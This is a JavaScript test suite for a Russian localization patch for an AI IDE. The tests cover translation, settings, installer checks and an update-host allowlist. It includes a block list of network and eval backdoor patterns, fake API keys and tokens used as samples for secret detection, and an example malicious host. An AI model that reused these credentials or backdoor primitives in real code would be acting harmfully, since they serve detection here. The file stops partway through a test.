#!/usr/bin/env node
'use strict';

/**
 * Self-contained test suite for antigravity-ru (zero external test runner required).
 */
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const { build, OUT_FILE } = require('./build.cjs');
const { run: runDictLint } = require('./lint-dict.cjs');

let passed = 0;
function test(name, fn) {
    fn();
    passed++;
    console.log(`  PASS  ${name}`);
}

console.log('[test] Checking dictionaries & regex rules...');
test('lint-dict passes with 0 duplicates, 0 overlaps, 0 duplicate regexes', () => {
    const res = runDictLint(false);
    assert.strictEqual(res.ok, true, res.errors.join('; '));
});

console.log('[test] Building dist/ru-localization.js...');
build();
const bundleCode = fs.readFileSync(OUT_FILE, 'utf8');

function createSandboxWindow(initialLang, sharedNativeMap, sharedCookieJar) {
    const store = new Map();
    if (initialLang) store.set('antigravity_ru_lang', initialLang);

    const nativeMap = sharedNativeMap || new Map();
    const cookieJar = sharedCookieJar || new Map();

    const elementsById = new Map();
    const makeEl = (tag) => {
        const el = {
            tagName: String(tag || 'DIV').toUpperCase(),
            nodeType: 1,
            id: '',
            className: '',
            type: '',
            textContent: '',
            title: '',
            style: {},
            childNodes: [],
            attrs: new Map(),
            _listeners: new Map(),
            get firstChild() { return this.childNodes[0] || null; },
            setAttribute(k, v) { this.attrs.set(k, String(v)); },
            getAttribute(k) { return this.attrs.has(k) ? this.attrs.get(k) : null; },
            hasAttribute(k) { return this.attrs.has(k); },
            removeAttribute(k) { this.attrs.delete(k); },
            closest() { return null; },
            querySelector(sel) {
                const match = (n) => {
                    if (!n || n.nodeType !== 1) return false;
                    if (sel.startsWith('.')) return String(n.className || '').split(/\s+/).includes(sel.slice(1));
                    return n.tagName === sel.toUpperCase();
                };
                const walk = (arr) => {
                    for (const c of arr) {
                        if (match(c)) return c;
                        if (c && c.childNodes && c.childNodes.length) {
                            const hit = walk(c.childNodes);
                            if (hit) return hit;
                        }
                    }
                    return null;
                };
                return walk(this.childNodes);
            },
            addEventListener(type, fn) {
                if (!this._listeners.has(type)) this._listeners.set(type, []);
                this._listeners.get(type).push(fn);
            },
            click() {
                const fns = this._listeners.get('click') || [];
                for (const fn of fns) fn({ preventDefault() {}, stopPropagation() {} });
            },
            appendChild(child) {
                this.childNodes.push(child);
                if (child && typeof child === 'object') child.parentElement = this;
                if (child && child.id) elementsById.set(child.id, child);
                return child;
            },
            insertBefore(child, ref) {
                const idx = this.childNodes.indexOf(ref);
                if (idx >= 0) this.childNodes.splice(idx, 0, child);
                else this.childNodes.unshift(child);
                if (child && typeof child === 'object') child.parentElement = this;
                if (child && child.id) elementsById.set(child.id, child);
                return child;
            },
            remove() {
                const dropIds = (node) => {
                    if (!node || typeof node !== 'object') return;
                    if (node.id) elementsById.delete(node.id);
                    if (Array.isArray(node.childNodes)) {
                        for (const ch of node.childNodes) dropIds(ch);
                    }
                };
                dropIds(this);
                if (this.parentElement && Array.isArray(this.parentElement.childNodes)) {
                    const idx = this.parentElement.childNodes.indexOf(this);
                    if (idx >= 0) this.parentElement.childNodes.splice(idx, 1);
                }
            }
        };
        return el;
    };

    const head = makeEl('HEAD');
    const body = makeEl('BODY');
    const listeners = new Map();

    const sandbox = {
        window: null,
        self: null,
        top: null,
        localStorage: {
            getItem: (k) => (store.has(k) ? store.get(k) : null),
            setItem: (k, v) => { store.set(k, String(v)); },
            removeItem: (k) => { store.delete(k); }
        },
        document: {
            head,
            body,
            documentElement: head,
            get cookie() {
                return Array.from(cookieJar.entries()).map(([k, v]) => `${k}=${v}`).join('; ');
            },
            set cookie(raw) {
                const pair = String(raw || '').split(';')[0];
                const eq = pair.indexOf('=');
                if (eq > 0) cookieJar.set(pair.slice(0, eq).trim(), pair.slice(eq + 1).trim());
            },
            createElement: makeEl,
            getElementById: (id) => elementsById.get(id) || null,
            querySelectorAll: () => [],
            createTreeWalker: () => ({ nextNode: () => null }),
            addEventListener() {},
            removeEventListener() {}
        },
        __antigravity_ru_storage: {
            getItemSync: (k) => (nativeMap.has(k) ? nativeMap.get(k) : null),
            setItem: (k, v) => { nativeMap.set(k, String(v)); return true; }
        },
        MutationObserver: class {
            observe() {}
            disconnect() {}
            takeRecords() { return []; }
        },
        Node: { ELEMENT_NODE: 1, TEXT_NODE: 3 },
        NodeFilter: { SHOW_TEXT: 4 },
        addEventListener(type, fn) {
            if (!listeners.has(type)) listeners.set(type, []);
            listeners.get(type).push(fn);
        },
        removeEventListener() {},
        setInterval: () => 1,
        clearInterval: () => {},
        setTimeout,
        clearTimeout,
        console,
        __store: store,
        __elementsById: elementsById,
        __listeners: listeners
    };
    sandbox.window = sandbox;
    sandbox.self = sandbox;
    sandbox.top = sandbox;
    sandbox.window.location = { protocol: 'http:', pathname: '/', search: '' };
    vm.createContext(sandbox);
    vm.runInContext(bundleCode, sandbox, { filename: 'ru-localization.js' });
    return sandbox;
}

const win = createSandboxWindow();
const tr = win.__antigravity_translate_string;

test('exports __antigravity_translate_string and RU/EN switcher API', () => {
    assert.strictEqual(typeof tr, 'function');
    assert.strictEqual(typeof win.__antigravity_get_lang, 'function');
    assert.strictEqual(typeof win.__antigravity_set_lang, 'function');
    assert.strictEqual(typeof win.__antigravity_toggle_lang, 'function');
    assert.strictEqual(win.__antigravity_get_lang(), 'ru');
});

test('displays current package.json version inside settings panel header', () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(__dirname, 'package.json'), 'utf8'));
    const verEl = win.__elementsById.get('agy-ru-version');
    const gearEl = win.__elementsById.get('antigravity-ru-gear');
    assert.strictEqual(win.__antigravity_ru_version, pkg.version);
    assert.ok(verEl, 'version badge #agy-ru-version should be mounted in settings panel');
    assert.strictEqual(verEl.textContent, `v${pkg.version}`);
    assert.ok(gearEl && gearEl.title.includes(`v${pkg.version}`), 'gear tooltip should include version');
});

test('tabbed settings panel switches tabs (click + arrow keys), hides inactive panes, and supports Reset', () => {
    const panelApi = win.__antigravity_ru_panel;
    assert.ok(panelApi, 'panel API should be exported');
    assert.strictEqual(panelApi.getTab(), 'lang');

    const tabLang = win.__elementsById.get('agy-ru-tab-lang');
    const tabAppear = win.__elementsById.get('agy-ru-tab-appearance');
    const tabChat = win.__elementsById.get('agy-ru-tab-chat');
    const paneLang = win.__elementsById.get('agy-ru-pane-lang');
    const paneAppear = win.__elementsById.get('agy-ru-pane-appearance');
    const paneChat = win.__elementsById.get('agy-ru-pane-chat');
    assert.strictEqual(win.__elementsById.has('agy-ru-opt-collector'), false, 'dev collector toggle should be hidden from settings panel');

    assert.strictEqual(tabLang.getAttribute('aria-selected'), 'true');
    assert.strictEqual(paneLang.hasAttribute('hidden'), false);
    assert.strictEqual(paneAppear.hasAttribute('hidden'), true);
    assert.strictEqual(paneChat.hasAttribute('hidden'), true);

    // Click second tab
    tabAppear.click();
    assert.strictEqual(panelApi.getTab(), 'appearance');
    assert.strictEqual(tabAppear.getAttribute('aria-selected'), 'true');
    assert.strictEqual(tabLang.getAttribute('aria-selected'), 'false');
    assert.strictEqual(paneAppear.hasAttribute('hidden'), false);
    assert.strictEqual(paneLang.hasAttribute('hidden'), true);

    // ArrowRight keyboard navigation from appearance -> chat
    const keyHandlers = tabAppear._listeners.get('keydown') || [];
    keyHandlers.forEach((fn) => fn({ key: 'ArrowRight', preventDefault() {}, stopPropagation() {} }));
    assert.strictEqual(panelApi.getTab(), 'chat');
    assert.strictEqual(tabChat.getAttribute('aria-selected'), 'true');
    assert.strictEqual(paneChat.hasAttribute('hidden'), false);
    assert.strictEqual(paneAppear.hasAttribute('hidden'), true);

    // Reset button restores default settings
    win.__antigravity_ru_settings.update({ devRussian: true, chatWidth: 'full', chatFontScale: '120', codeLigatures: false });
    const resetBtn = win.__elementsById.get('agy-ru-reset-cfg');
    assert.ok(resetBtn, 'reset button should be mounted');
    resetBtn.click();
    assert.strictEqual(win.__antigravity_ru_settings.get().devRussian, false);
    assert.strictEqual(win.__antigravity_ru_settings.get().chatWidth, 'default');
    assert.strictEqual(win.__antigravity_ru_settings.get().chatFontScale, '100');
    assert.strictEqual(win.__antigravity_ru_settings.get().codeLigatures, true);

    panelApi.setTab('lang');
});

test('translates exact UI dictionary entries', () => {
    assert.strictEqual(tr('Stop'), 'Остановить');
    assert.strictEqual(tr('Background Task'), 'Фоновая задача');
    assert.strictEqual(tr('Needs Attention'), 'Требует внимания');
});

test('translates regex/dynamic entries with Russian pluralization', () => {
    assert.strictEqual(tr('Card 2 of 5'), 'Карточка 2 из 5');
    assert.strictEqual(tr('board (1 message)'), 'доска (1 сообщение)');
    assert.strictEqual(tr('board (2 messages)'), 'доска (2 сообщения)');
    assert.strictEqual(tr('board (5 messages)'), 'доска (5 сообщений)');
});

test('does NOT corrupt prototype properties like "Constructor" or "__proto__"', () => {
    assert.strictEqual(tr('Constructor'), 'Constructor');
    assert.strictEqual(tr('__proto__'), '__proto__');
    assert.strictEqual(tr('toString'), 'toString');
    assert.strictEqual(tr('valueOf'), 'valueOf');
});

test('RU <-> EN switcher toggles mode, persists to localStorage, and updates pill', () => {
    const pill = win.__elementsById.get('antigravity-ru-switcher');
    assert.ok(pill, 'switcher pill should be mounted');
    assert.ok(win.__elementsById.get('antigravity-ru-gear'), 'settings gear should be mounted');
    assert.ok(win.__elementsById.get('antigravity-ru-panel'), 'settings panel should be mounted');
    assert.strictEqual(pill.textContent, 'RU');

    win.__antigravity_toggle_lang();
    assert.strictEqual(win.__antigravity_get_lang(), 'en');
    assert.strictEqual(win.__store.get('antigravity_ru_lang'), 'en');
    assert.strictEqual(pill.textContent, 'EN');
    assert.strictEqual(tr('Stop'), 'Stop');

    win.__antigravity_toggle_lang();
    assert.strictEqual(win.__antigravity_get_lang(), 'ru');
    assert.strictEqual(win.__store.get('antigravity_ru_lang'), 'ru');
    assert.strictEqual(pill.textContent, 'RU');
    assert.strictEqual(tr('Stop'), 'Остановить');
});

test('Dev-Russian preset keeps Git/IDE terms in English while translating normal UI', () => {
    const pill = win.__elementsById.get('antigravity-ru-switcher');
    win.__antigravity_ru_settings.update({ devRussian: true });
    assert.strictEqual(pill.textContent, 'RU·dev');
    assert.strictEqual(tr('Commit'), 'Commit');
    assert.strictEqual(tr('Push'), 'Push');
    assert.strictEqual(tr('Branch'), 'Branch');
    assert.strictEqual(tr('Workspace'), 'Workspace');
    assert.strictEqual(tr('Stop'), 'Остановить');
    assert.strictEqual(tr('Background Task'), 'Фоновая задача');

    // DOM-level check: translateTextNode must also preserve Dev-Russian terms
    const chip = win.document.createElement('SPAN');
    const commitNode = { nodeType: 3, nodeValue: 'Commit', parentElement: chip };
    win.__antigravity_ru_engine.translateTextNode(commitNode);
    assert.strictEqual(commitNode.nodeValue, 'Commit');

    win.__antigravity_ru_settings.update({ devRussian: false });
    assert.strictEqual(pill.textContent, 'RU');
});

test('Zen UI settings widen chat ancestors and hide ONLY Upgrade banner (keeping View usage intact)', () => {
    // Build mock chat column + model dropdown DOM
    const makeNode = (tag, opts = {}) => {
        const el = win.document.createElement(tag);
        el.className = opts.className || '';
        el.textContent = opts.textContent || '';
        el.parentElement = opts.parentElement || null;
        el.getBoundingClientRect = () => ({ height: opts.height || 40, width: opts.width || 300 });
        return el;
    };

    const chatCol = makeNode('DIV', { className: 'mx-auto max-w-3xl', parentElement: win.document.body });
    const msg = makeNode('DIV', { parentElement: chatCol });
    msg.setAttribute('data-testid', 'agent-response');

    const modelMenu = makeNode('DIV', {
        textContent: 'Модель Gemini 4 Neon Просмотр использования Google AI Pro Повышенные лимиты Перейти на AI Ultra',
        parentElement: win.document.body,
        height: 320
    });
    const usageRow = makeNode('DIV', { textContent: 'Просмотр использования', parentElement: modelMenu, height: 36 });
    const upgradeFooter = makeNode('DIV', {
        textContent: 'Google AI Pro Повышенные лимиты в AI Ultra Перейти на AI Ultra',
        parentElement: modelMenu,
        height: 58
    });
    const upgradeBtn = makeNode('BUTTON', { textContent: 'Перейти на AI Ultra', parentElement: upgradeFooter, height: 32 });

    const origQSA = win.document.querySelectorAll;
    win.document.querySelectorAll = (sel) => {
        if (sel.includes('agent-response')) return [msg];
        if (sel === 'button, a, [role="button"]') return [upgradeBtn];
        if (sel === '[data-agy-ru-wide="1"]') return chatCol.getAttribute('data-agy-ru-wide') === '1' ? [chatCol] : [];
        if (sel === '[data-agy-ru-upgrade-hidden="1"]') return upgradeFooter.getAttribute('data-agy-ru-upgrade-hidden') === '1' ? [upgradeFooter] : [];
        return [];
    };

    try {
        win.__antigravity_ru_settings.update({ chatWidth: 'wide', hideUpgradeBanner: true });
        const zenStyle = win.__elementsById.get('antigravity-ru-zen-style');
        assert.ok(zenStyle, 'zen style tag should be injected');
        assert.ok(zenStyle.textContent.includes('1120px'));
        assert.strictEqual(chatCol.getAttribute('data-agy-ru-wide'), '1');
        assert.strictEqual(upgradeFooter.getAttribute('data-agy-ru-upgrade-hidden'), '1');
        assert.strictEqual(usageRow.getAttribute('data-agy-ru-upgrade-hidden'), null);
        assert.strictEqual(modelMenu.getAttribute('data-agy-ru-upgrade-hidden'), null);

        win.__antigravity_ru_settings.update({
            chatWidth: 'default',
            hideUpgradeBanner: false,
            chatFontScale: '100',
            codeLigatures: true,
            codeFolding: false,
            turnNav: false
        });
        assert.strictEqual(win.__elementsById.has('antigravity-ru-zen-style'), false);
        assert.strictEqual(chatCol.getAttribute('data-agy-ru-wide'), null);
        assert.strictEqual(upgradeFooter.getAttribute('data-agy-ru-upgrade-hidden'), null);
        win.__antigravity_ru_settings.reset();
    } finally {
        win.document.querySelectorAll = origQSA;
    }
});

test('Workbench UX: chat font scale, code ligatures, long code-block folding (>=48 lines), and Alt+Up/Down turn nav', () => {
    const s = createSandboxWindow();
    const longPre = s.document.createElement('PRE');
    longPre.textContent = Array.from({ length: 60 }, (_, i) => `const line${i} = ${i};`).join('\n');
    const shortPre = s.document.createElement('PRE');
    shortPre.textContent = 'const a = 1;\nconst b = 2;';

    const turn1 = s.document.createElement('DIV');
    const turn2 = s.document.createElement('DIV');
    let scrolledTo = null;
    turn1.scrollIntoView = () => { scrolledTo = turn1; };
    turn2.scrollIntoView = () => { scrolledTo = turn2; };

    const origQSA = s.document.querySelectorAll;
    s.document.querySelectorAll = (sel) => {
        if (sel === 'pre') return [longPre, shortPre];
        if (sel === '.agy-ru-code-fold-bar') {
            const bar = longPre.querySelector('.agy-ru-code-fold-bar');
            return bar ? [bar] : [];
        }
        if (sel === '[data-agy-ru-code-foldable="1"]') {
            return longPre.getAttribute('data-agy-ru-code-foldable') === '1' ? [longPre] : [];
        }
        if (sel === '[data-testid="user-message-content"]') return [turn1, turn2];
        if (sel === '[data-agy-ru-turn-focus="1"]') {
            return [turn1, turn2].filter((t) => t.getAttribute('data-agy-ru-turn-focus') === '1');
        }
        return [];
    };

    try {
        s.__antigravity_ru_settings.update({ chatFontScale: '110', codeLigatures: false, codeFolding: true, turnNav: true });
        const zenStyle = s.__elementsById.get('antigravity-ru-zen-style');
        assert.ok(zenStyle.textContent.includes('font-size: 110%'), 'chat font scale CSS should be applied');
        assert.ok(zenStyle.textContent.includes('font-variant-ligatures: none'), 'code ligatures disable CSS should be applied');

        assert.strictEqual(longPre.getAttribute('data-agy-ru-code-foldable'), '1');
        assert.strictEqual(longPre.getAttribute('data-agy-ru-code-folded'), '0', 'long code block starts expanded');
        assert.strictEqual(shortPre.getAttribute('data-agy-ru-code-foldable'), null, 'short code block is untouched');

        const foldBtn = longPre.querySelector('.agy-ru-code-fold-btn');
        assert.ok(foldBtn, 'sticky fold button should be mounted on >=48 line block');
        assert.ok(foldBtn.textContent.includes('Свернуть'));
        foldBtn.click();
        assert.strictEqual(longPre.getAttribute('data-agy-ru-code-folded'), '1');
        assert.ok(foldBtn.textContent.includes('Развернуть'));

        // Turn navigation Alt+Up / Alt+Down
        s.__antigravity_ru_workbench.resetTurnNavIndex();
        const movedUp = s.__antigravity_ru_workbench.navigateTurn(-1);
        assert.strictEqual(movedUp, turn1);
        assert.strictEqual(scrolledTo, turn1);
        assert.strictEqual(turn1.getAttribute('data-agy-ru-turn-focus'), '1');
        const movedDown = s.__antigravity_ru_workbench.navigateTurn(1);
        assert.strictEqual(movedDown, turn2);
        assert.strictEqual(scrolledTo, turn2);

        // Disabling codeFolding cleanly strips injected bars and attributes
        s.__antigravity_ru_settings.update({ codeFolding: false });
        assert.strictEqual(longPre.getAttribute('data-agy-ru-code-foldable'), null);
        assert.strictEqual(longPre.querySelector('.agy-ru-code-fold-bar'), null);
    } finally {
        s.document.querySelectorAll = origQSA;
    }
});

test('DOM engine ping-pong circuit breaker & external auto-yield prevent fighting React/mods', () => {
    const s = createSandboxWindow();
    const eng = s.__antigravity_ru_engine;
    assert.ok(eng, 'engine diagnostic API should exist');

    // 1. Ping-pong circuit breaker: simulate React reverting the same text node back to English repeatedly
    const btn = s.document.createElement('BUTTON');
    const txt = { nodeType: 3, nodeValue: 'Stop', parentElement: btn };
    btn.childNodes.push(txt);
    for (let i = 0; i < 5; i++) {
        txt.nodeValue = 'Stop';
        eng.translateTextNode(txt);
        assert.strictEqual(txt.nodeValue, 'Остановить');
    }
    // 6th rapid overwrite within window trips the circuit breaker and stops fighting
    txt.nodeValue = 'Stop';
    eng.translateTextNode(txt);
    assert.strictEqual(txt.nodeValue, 'Stop', 'circuit breaker must pause translating flapping node');
    assert.ok(eng.getStats().pingPongTrips >= 1, 'trip counter should increment');

    // 2. Auto-yield via external marker attribute & global flag
    const extBtn = s.document.createElement('BUTTON');
    extBtn.closest = (sel) => (sel.includes('data-i18n-managed="external"') ? extBtn : null);
    const extTxt = { nodeType: 3, nodeValue: 'Stop', parentElement: extBtn };
    eng.translateTextNode(extTxt);
    assert.strictEqual(extTxt.nodeValue, 'Stop', 'externally managed node must be skipped');

    s.__antigravity_external_i18n = true;
    const normalBtn = s.document.createElement('BUTTON');
    const normalTxt = { nodeType: 3, nodeValue: 'Stop', parentElement: normalBtn };
    eng.translateTextNode(normalTxt);
    assert.strictEqual(normalTxt.nodeValue, 'Stop', 'global external i18n yield must pause translations');
    s.__antigravity_external_i18n = false;
});

test('Settings JSON export/import sanitizes values and syncs settings to subframes', () => {
    const s = createSandboxWindow();
    s.__antigravity_ru_settings.update({
        devRussian: true,
        chatWidth: 'full',
        chatFontScale: '120',
        codeLigatures: false,
        codeFolding: false,
        turnNav: false
    });
    const exported = s.__antigravity_ru_settings.exportJson();
    const parsed = JSON.parse(exported);
    assert.strictEqual(parsed.format, 'antigravity-ru-settings');
    assert.strictEqual(parsed.settings.chatFontScale, '120');
    assert.strictEqual(parsed.settings.codeLigatures, false);

    // Import into a fresh window (with malicious/invalid field mixed in)
    const s2 = createSandboxWindow();
    const badRes = s2.__antigravity_ru_settings.importJson('{not valid json');
    assert.strictEqual(badRes.ok, false);

    const payload = JSON.parse(exported);
    payload.settings.chatFontScale = '999'; // invalid -> must sanitize to '100'
    payload.settings.extraProp = 'ignored';
    const okRes = s2.__antigravity_ru_settings.importJson(JSON.stringify(payload));
    assert.strictEqual(okRes.ok, true);
    assert.strictEqual(s2.__antigravity_ru_settings.get().chatFontScale, '100');
    assert.strictEqual(s2.__antigravity_ru_settings.get().chatWidth, 'full');
    assert.strictEqual(s2.__antigravity_ru_settings.get().codeLigatures, false);
    assert.strictEqual('extraProp' in s2.__antigravity_ru_settings.get(), false);

    // Subframe postMessage settings sync (strictly accepts parent/top, rejects untrusted source)
    const msgListeners = s2.__listeners.get('message') || [];
    assert.ok(msgListeners.length > 0);
    msgListeners.forEach((fn) => fn({
        source: {},
        data: { type: 'ANTIGRAVITY_RU_SETTINGS_SYNC', settings: { chatFontScale: '90', codeLigatures: true } }
    }));
    assert.strictEqual(s2.__antigravity_ru_settings.get().chatFontScale, '100', 'untrusted iframe source must be ignored');

    const trustedTop = vm.runInContext('window.top', s2);
    msgListeners.forEach((fn) => fn({
        source: trustedTop,
        data: { type: 'ANTIGRAVITY_RU_SETTINGS_SYNC', settings: { chatFontScale: '90', codeLigatures: true } }
    }));
    assert.strictEqual(s2.__antigravity_ru_settings.get().chatFontScale, '90');
    assert.strictEqual(s2.__antigravity_ru_settings.get().codeLigatures, true);
});

test('Secret Guard detects and redacts leaked keys/tokens with zero false positives', () => {
    const sec = win.__antigravity_ru_secrets;
    assert.ok(sec, 'secret guard API should exist');

    assert.strictEqual(sec.scan('Обычный текст и const x = 42; console.log("ok")').length, 0);

    const sample = [
        'google=AIzaSyA1234567890abcdefghij1234567890ab',
        'gh=ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD',
        'openai=sk-proj-1234567890abcdefghijklmnop',
        'aws=AKIAIOSFODNN7EXAMPLE',
        'db=postgres://admin:SuperSecretPass@db.example.com:5432/app',
        'auth=Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTYifQ.signature1234567890abcdef'
    ].join('\n');

    const hits = sec.scan(sample);
    const ids = new Set(hits.map((h) => h.id));
    assert.ok(ids.has('google_api_key'));
    assert.ok(ids.has('github_token'));
    assert.ok(ids.has('ai_provider_key'));
    assert.ok(ids.has('aws_access_key'));
    assert.ok(ids.has('url_credentials'));
    assert.ok(ids.has('jwt'));

    const redacted = sec.redact(sample);
    assert.strictEqual(redacted.includes('AIzaSyA1234567890'), false);
    assert.strictEqual(redacted.includes('ghp_1234567890'), false);
    assert.strictEqual(redacted.includes('SuperSecretPass'), false);
    assert.ok(redacted.includes('postgres://admin:[REDACTED:URL_PASSWORD]@db.example.com:5432/app'));
    assert.strictEqual(sec.scan(redacted).length, 0);
});

test('opt-in dev collector is OFF by default and exports clean JSON when enabled', () => {
    const col = win.__antigravity_ru_collector;
    assert.ok(col, 'collector API should exist');
    assert.strictEqual(col.isEnabled(), false);
    assert.strictEqual(win.__elementsById.has('antigravity-ru-collector'), false);

    col.enable();
    assert.strictEqual(col.isEnabled(), true);
    assert.strictEqual(win.__elementsById.has('antigravity-ru-collector'), true);

    // Trigger candidate collection via a mock text node
    const parent = win.document.createElement('BUTTON');
    const textNode = { nodeType: 3, nodeValue: 'Quantum Flux Capacitor', parentElement: parent };
    win.document.createTreeWalker = () => {
        let done = false;
        return { nextNode: () => (done ? null : ((done = true), textNode)) };
    };
    col.enable();
    const parsed = JSON.parse(col.toJson());
    assert.strictEqual(parsed['quantum flux capacitor'], '');

    col.clear();
    assert.strictEqual(col.getEntries().length, 0);
    col.disable();
    assert.strictEqual(col.isEnabled(), false);
    assert.strictEqual(win.__elementsById.has('antigravity-ru-collector'), false);
});

test('bundle contains zero network/MCP/HTTP/eval backdoors, zero personal paths, and fits size budget', () => {
    const forbidden = [
        '127.0.0.1:39228',
        'raw.githubusercontent.com',
        '(0, eval)',
        'new Function(',
        'new XMLHttpRequest',
        'new WebSocket(',
        'http.createServer',
        'net.createServer',
        'C:\\\\Antigravity projects',
        'passwall'
    ];
    for (const token of forbidden) {
        assert.strictEqual(bundleCode.includes(token), false, `bundle must not contain forbidden token: ${token}`);
    }
    assert.strictEqual(/\bfetch\s*\(/.test(bundleCode), false, 'bundle must not call fetch()');
    assert.strictEqual(/\beval\s*\(/.test(bundleCode), false, 'bundle must not call eval()');
    const sizeBytes = Buffer.byteLength(bundleCode, 'utf8');
    assert.ok(sizeBytes < 4.5 * 1024 * 1024, `bundle size budget exceeded: ${(sizeBytes / 1024 / 1024).toFixed(2)} MB`);
});

test('CI version & CHANGELOG hygiene gate: package.json, package-lock.json, and CHANGELOG.md are in sync', () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(__dirname, 'package.json'), 'utf8'));
    const lock = JSON.parse(fs.readFileSync(path.join(__dirname, 'package-lock.json'), 'utf8'));
    const changelog = fs.readFileSync(path.join(__dirname, 'CHANGELOG.md'), 'utf8');
    assert.match(pkg.version, /^\d+\.\d+\.\d+$/, 'package.json version must be strict SemVer');
    assert.strictEqual(lock.version, pkg.version, 'package-lock.json version must match package.json');
    assert.strictEqual(lock.packages[''].version, pkg.version, 'package-lock.json root package version must match package.json');
    const esc = pkg.version.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    const sectionRe = new RegExp(`## \\[${esc}\\][^\\n]*\\n([\\s\\S]*?)(?=\\n---\\n|\\n## \\[|$)`);
    const match = changelog.match(sectionRe);
    assert.ok(match && match[1].trim().length > 20, `CHANGELOG.md must contain release notes section for [${pkg.version}]`);
});

test('patcher --doctor returns structured diagnostics without throwing', () => {
    const { runDoctor } = require('./patcher.cjs');
    const fakePaths = {
        appBundle: path.join(__dirname, '__nonexistent_ag__'),
        asarPath: path.join(__dirname, '__nonexistent_ag__', 'app.asar'),
        bakPath: path.join(__dirname, '__nonexistent_ag__', 'app.asar.bak')
    };
    const res = runDoctor(fakePaths, { silent: true });
    assert.strictEqual(typeof res.ok, 'boolean');
    assert.strictEqual(res.ok, false, 'missing app.asar should fail doctor');
    assert.ok(Array.isArray(res.checks) && res.checks.length >= 3);
    assert.strictEqual(res.checks.find((c) => c.name === 'Node.js').level, 'OK');
});

test('settings & language persist across IDE restarts with new random localhost port (wiped localStorage)', () => {
    const nativeMap = new Map();
    const cookieJar = new Map();

    // Session 1 (e.g. http://127.0.0.1:51111)
    const s1 = createSandboxWindow(null, nativeMap, cookieJar);
    s1.__antigravity_ru_settings.update({ devRussian: true, chatWidth: 'wide', hideUpgradeBanner: true, secretGuard: false });
    s1.__antigravity_set_lang('en');

    // Session 2 (new random port -> fresh empty localStorage, same native app_storage.json)
    const s2 = createSandboxWindow(null, nativeMap, new Map());
    assert.strictEqual(s2.__antigravity_get_lang(), 'en');
    const expectedPersisted = {
        devRussian: true,
        secretGuard: false,
        chatWidth: 'wide',
        hideUpgradeBanner: true,
        chatFontScale: '100',
        codeLigatures: true,
        codeFolding: true,
        turnNav: true,
        theme: 'default',
        accent: 'blue',
        wallpaper: 'none',
        wallpaperOpacity: '35',
        wallpaperBlur: '0',
        ambientFx: 'none',
        ambientIntensity: 'medium',
        composerGlow: false,
        cursorGlow: false,
        typingSparks: false,
        promptTokens: true,
        commandShield: true,
        privacyCurtain: false,
        autoHidePill: false,
        autoCheckUpdates: true
    };
    assert.deepStrictEqual(
        JSON.parse(JSON.stringify(s2.__antigravity_ru_settings.get())),
        expectedPersisted
    );

    // Session 3 (native storage unavailable -> falls back to host-scoped cookie across ports)
    const s3 = createSandboxWindow(null, new Map(), cookieJar);
    assert.strictEqual(s3.__antigravity_get_lang(), 'en');
    assert.deepStrictEqual(
        JSON.parse(JSON.stringify(s3.__antigravity_ru_settings.get())),
        expectedPersisted
    );
});

test('verified installers exist, enforce SHA256SUMS.txt, support auto-restart & exit code 2, and never pull mutable main branch', () => {
    for (const file of ['install.ps1', 'install.sh']) {
        const content = fs.readFileSync(path.join(__dirname, file), 'utf8');
        assert.ok(content.includes('SHA256SUMS.txt'), `${file} must verify SHA256SUMS.txt`);
        assert.ok(content.includes('npm ci --omit=dev --ignore-scripts'), `${file} must use pinned npm ci --ignore-scripts`);
        assert.ok(content.includes('--restart'), `${file} must support automatic IDE restart`);
        assert.ok(content.includes('custom-dict.json'), `${file} must preserve user src/custom-dict.json`);
        assert.strictEqual(content.includes('raw.githubusercontent.com'), false, `${file} must not pull raw main`);
    }
    const ps1Buf = fs.readFileSync(path.join(__dirname, 'install.ps1'));
    const ps1Str = ps1Buf.toString('utf8');
    assert.strictEqual(ps1Str.includes('Antigravity (RU).lnk'), false, 'install.ps1 must not create a duplicate Desktop shortcut');
    assert.ok(ps1Str.includes('--no-shortcut'), 'install.ps1 must forward -NoShortcut to patcher.cjs');
    assert.strictEqual(typeof require('./patcher.cjs').syncWindowsShortcuts, 'function', 'patcher.cjs must export syncWindowsShortcuts');
    assert.strictEqual(
        ps1Buf[0] === 0xEF && ps1Buf[1] === 0xBB && ps1Buf[2] === 0xBF,
        false,
        'install.ps1 must not have a UTF-8 BOM (breaks irm | iex in Windows PowerShell 5.1)'
    );
    for (let i = 0; i < ps1Buf.length; i++) {
        assert.ok(ps1Buf[i] <= 0x7F, `install.ps1 must be pure 7-bit ASCII for PowerShell 5.1 irm | iex (found byte 0x${ps1Buf[i].toString(16)} at offset ${i})`);
    }
});

test('update.cjs SemVer comparison, SHA256SUMS parsing, strict HTTPS host allowlist & dev-repo guard', () => {
    const upd = require('./update.cjs');
    assert.strictEqual(upd.compareSemVer('v1.4.0', '1.3.0'), 1);
    assert.strictEqual(upd.compareSemVer('v1.3.0', '1.3.0'), 0);
    assert.strictEqual(upd.compareSemVer('v1.2.9', '1.3.0'), -1);
    assert.strictEqual(upd.compareSemVer('v2.0.0', 'v1.99.99'), 1);

    const parsed = upd.parseSha256Sums([
        'a'.repeat(64) + '  ru-localization.js',
        'B'.repeat(64) + ' *patcher.cjs',
        'malformed line'
    ].join('\n'));
    assert.strictEqual(parsed['ru-localization.js'], 'a'.repeat(64));
    assert.strictEqual(parsed['patcher.cjs'], 'b'.repeat(64));
    assert.strictEqual(Object.keys(parsed).length, 2);

    assert.strictEqual(upd.isAllowedDownloadUrl('https://github.com/Lasckuer/antigravity-ru/releases/download/v1.4.0/SHA256SUMS.txt'), true);
    assert.strictEqual(upd.isAllowedDownloadUrl('https://objects.githubusercontent.com/some/blob'), true);
    assert.strictEqual(upd.isAllowedDownloadUrl('http://github.com/Lasckuer/antigravity-ru'), false, 'HTTP must be blocked');
    assert.strictEqual(upd.isAllowedDownloadUrl('https://evil.example.com/SHA256SUMS.txt'), false, 'non-GitHub host must be blocked');
    assert.strictEqual(upd.isAllowedDownloadUrl('https://raw.githubusercontent.com/Lasckuer/antigravity-ru/main/install.ps1'), false, 'raw mutable main must be blocked');
});

test('launch.cjs throttles auto-update checks (30 min TTL) and launch.vbs falls back to Antigravity.exe', () => {
    const launcher = require('./launch.cjs');
    const tmpCheck = path.join(__dirname, `temp_check_${process.pid}.json`);
    try {
